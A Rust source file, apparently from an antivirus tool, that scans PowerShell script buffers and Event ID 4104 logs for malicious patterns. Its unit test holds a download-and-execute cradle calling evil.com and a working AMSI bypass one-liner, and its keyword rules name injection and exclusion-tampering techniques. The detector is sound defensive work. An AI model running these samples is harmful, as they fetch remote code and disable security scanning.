use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum AmsiVerdict {
    Clean,
    Malicious { reason: String },
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScriptBlockFinding {
    pub source: String,
    pub reason: String,
}

/// Scans a script buffer (e.g., PowerShell, VBScript, JScript) for malicious deobfuscated commands.
pub fn scan_script_buffer(buffer: &[u8], _content_name: &str) -> AmsiVerdict {
    let content = String::from_utf8_lossy(buffer).to_lowercase();

    if (content.contains("invoke-expression") || content.contains("iex"))
        && (content.contains("downloadstring") || content.contains("frombase64string"))
    {
        return AmsiVerdict::Malicious {
            reason: "Deobfuscated in-memory download/execution cradle detected (IEX + DownloadString/Base64)".into(),
        };
    }

    if content.contains("virtualalloc")
        && (content.contains("createremotethread") || content.contains("marshal.copy"))
    {
        return AmsiVerdict::Malicious {
            reason: "Process/memory injection API sequence in script buffer".into(),
        };
    }

    if content.contains("amsiutils") || content.contains("amsiutil") || content.contains("amsiinitfailed") {
        return AmsiVerdict::Malicious {
            reason: "AMSI bypass attempt detected in script buffer".into(),
        };
    }

    if content.contains("add-mppreference") && content.contains("-exclusionpath") {
        return AmsiVerdict::Malicious {
            reason: "Defender/AV exclusion tampering attempt detected in script".into(),
        };
    }

    if content.contains("reflection.assembly") && content.contains("::load(") {
        return AmsiVerdict::Malicious {
            reason: "Reflective .NET assembly memory load detected in script".into(),
        };
    }

    AmsiVerdict::Clean
}

/// Queries recent PowerShell Script Block Logging (Event ID 4104) events on Windows and scans them via AMSI heuristics.
pub fn scan_powershell_event_logs(max_events: usize) -> Vec<ScriptBlockFinding> {
    #[cfg(target_os = "windows")]
    {
        use windows_sys::Win32::System::EventLog::{
            EvtClose, EvtNext, EvtQuery, EvtQueryChannelPath, EvtQueryReverseDirection,
            EvtRender, EvtRenderEventXml,
        };

        let channel: Vec<u16> = "Microsoft-Windows-PowerShell/Operational\0".encode_utf16().collect();
        let query: Vec<u16> = "*[System[(EventID=4104)]]\0".encode_utf16().collect();

        let h_query = unsafe {
            EvtQuery(
                0,
                channel.as_ptr(),
                query.as_ptr(),
                EvtQueryChannelPath | EvtQueryReverseDirection,
            )
        };
        if h_query == 0 {
            return Vec::new();
        }

        let mut findings = Vec::new();
        let mut events = [0isize; 16];
        let mut returned = 0u32;
        let mut scanned = 0usize;

        while scanned < max_events {
            let batch = events.len().min(max_events - scanned) as u32;
            let ok = unsafe { EvtNext(h_query, batch, events.as_mut_ptr(), 200, 0, &mut returned) };
            if ok == 0 || returned == 0 {
                break;
            }
            for &evt in &events[..returned as usize] {
                scanned += 1;
                let mut buf_used = 0u32;
                let mut prop_count = 0u32;
                let mut xml_buf = vec![0u16; 8192];
                let rok = unsafe {
                    EvtRender(
                        0,
                        evt,
                        EvtRenderEventXml,
                        (xml_buf.len() * 2) as u32,
                        xml_buf.as_mut_ptr() as *mut _,
                        &mut buf_used,
                        &mut prop_count,
                    )
                };
                if rok != 0 {
                    let wchar_len = (buf_used as usize / 2).min(xml_buf.len());
                    let xml = String::from_utf16_lossy(&xml_buf[..wchar_len]);
                    if let AmsiVerdict::Malicious { reason } = scan_script_buffer(xml.as_bytes(), "EventID_4104") {
                        findings.push(ScriptBlockFinding {
                            source: "PowerShell Event ID 4104".into(),
                            reason,
                        });
                    }
                }
                unsafe { EvtClose(evt) };
            }
        }

        unsafe { EvtClose(h_query) };
        return findings;
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = max_events;
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_amsi_script_buffer_scan() {
        let malicious_script = b"IEX ((New-Object Net.WebClient).DownloadString('http://evil.com/a.ps1'))";
        let verdict = scan_script_buffer(malicious_script, "sample.ps1");
        assert_ne!(verdict, AmsiVerdict::Clean);

        let bypass_attempt = b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)";
        let verdict2 = scan_script_buffer(bypass_attempt, "bypass.ps1");
        assert_ne!(verdict2, AmsiVerdict::Clean);

        let safe_script = b"Write-Host 'Hello from Sentinel AV'";
        assert_eq!(scan_script_buffer(safe_script, "safe.ps1"), AmsiVerdict::Clean);
    }
}
